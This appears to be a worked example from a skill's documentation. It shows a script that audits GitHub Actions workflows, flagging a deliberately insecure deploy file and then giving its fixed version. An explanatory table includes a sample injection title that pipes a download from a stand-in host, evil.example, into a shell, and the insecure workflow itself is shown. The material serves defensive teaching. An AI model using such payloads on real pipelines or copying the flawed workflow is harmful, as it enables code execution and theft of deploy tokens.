# Worked example. Checking two workflow files

The script was run in a sample repository with two workflow files. `ci.yml` is the starter from this skill. `deploy.yml` was written in a hurry and is shown below. The output is unedited.

```yaml
name: Deploy
on:
  push:
    branches: [main]
  pull_request_target:
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@main
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install
      - run: echo "Title is ${{ github.event.pull_request.title }}"
      - name: Ship
        continue-on-error: true
        run: |
          curl -H "Authorization: Bearer ${{ secrets.DEPLOY_TOKEN }}" https://deploy.example.com/hook
```
```
python scripts/workflow_check.py
```
```
PASS  .github/workflows/ci.yml
WARN  .github/workflows/deploy.yml:13  plain npm install. Use npm ci so the lockfile decides the versions
FAIL  .github/workflows/deploy.yml:14  untrusted event text is used inside a run line. Pass it through env
FAIL  .github/workflows/deploy.yml:18  a secret is written into a run line. Pass it through env on that step
FAIL  .github/workflows/deploy.yml  pull_request_target with a checkout of the pull request head runs untrusted code with secrets
WARN  .github/workflows/deploy.yml:7  job 'build' has no timeout-minutes
WARN  .github/workflows/deploy.yml:7  job 'build' runs with the default token rights. Add a permissions block
WARN  .github/workflows/deploy.yml:10  action actions/checkout@main follows a moving branch. Pin a version or a commit
WARN  .github/workflows/deploy.yml:16  continue-on-error lets a failing step pass
WARN  .github/workflows/deploy.yml  no concurrency group, so older runs on the same branch keep running
2 files, 3 fail, 6 warn
```

## The three fails, in plain words
| Fail | What an attacker or an accident does with it | Fix |
|---|---|---|
| `pull_request_target` with a checkout of the head | Anyone can open a pull request from a fork whose install script reads the deploy token | Trigger on `pull_request` for tests. Deploy only from `push` to the main branch |
| Pull request title inside `run` | A title such as `"; curl evil.example \| sh; "` runs as a shell command | Put the title in `env` and use `"$PR_TITLE"` |
| Secret inside `run` | The token is part of the command text | Put it in `env` on that one step |

## The file after the fixes
```yaml
name: Deploy
on:
  push:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: deploy-production
  cancel-in-progress: false
jobs:
  deploy:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    environment: production
    steps:
      - uses: actions/checkout@v4
      - run: npm ci
      - name: Ship
        run: ./scripts/deploy.sh
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```
A second run of the script prints `PASS` for both files. The person still has to add required reviewers to the `production` environment, since the file cannot do that.
